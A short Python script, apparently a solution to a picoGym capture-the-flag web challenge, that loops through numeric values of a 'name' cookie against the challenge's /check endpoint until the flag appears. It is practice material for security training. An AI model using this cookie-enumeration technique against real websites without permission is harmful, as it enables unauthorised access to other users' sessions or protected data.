import requests

# Prompt for the current challenge URL (since picoGym instances use temporary ports)
base_url = input("Enter the challenge URL (e.g., http://host:port): ").strip().rstrip("/")
check_url = f"{base_url}/check"

FLAG_PREFIX = "academy{"
INVALID_COOKIE_MSG = "That doesn't appear to be a valid cookie."

cookie_index = 0

# Loop indefinitely until we either find the flag or reach the end of the server's cookie list
while True:
    # Send an HTTP GET request with the 'Cookie: name=<cookie_index>' header
    response = requests.get(check_url, cookies={"name": str(cookie_index)})

    if FLAG_PREFIX in response.text:
        print(f"[+] Found flag at cookie name={cookie_index}!")
        print(response.text)
        break

    if INVALID_COOKIE_MSG in response.text:
        print(f"[-] Reached the end of the valid cookie list at index {cookie_index}.")
        break

    cookie_index += 1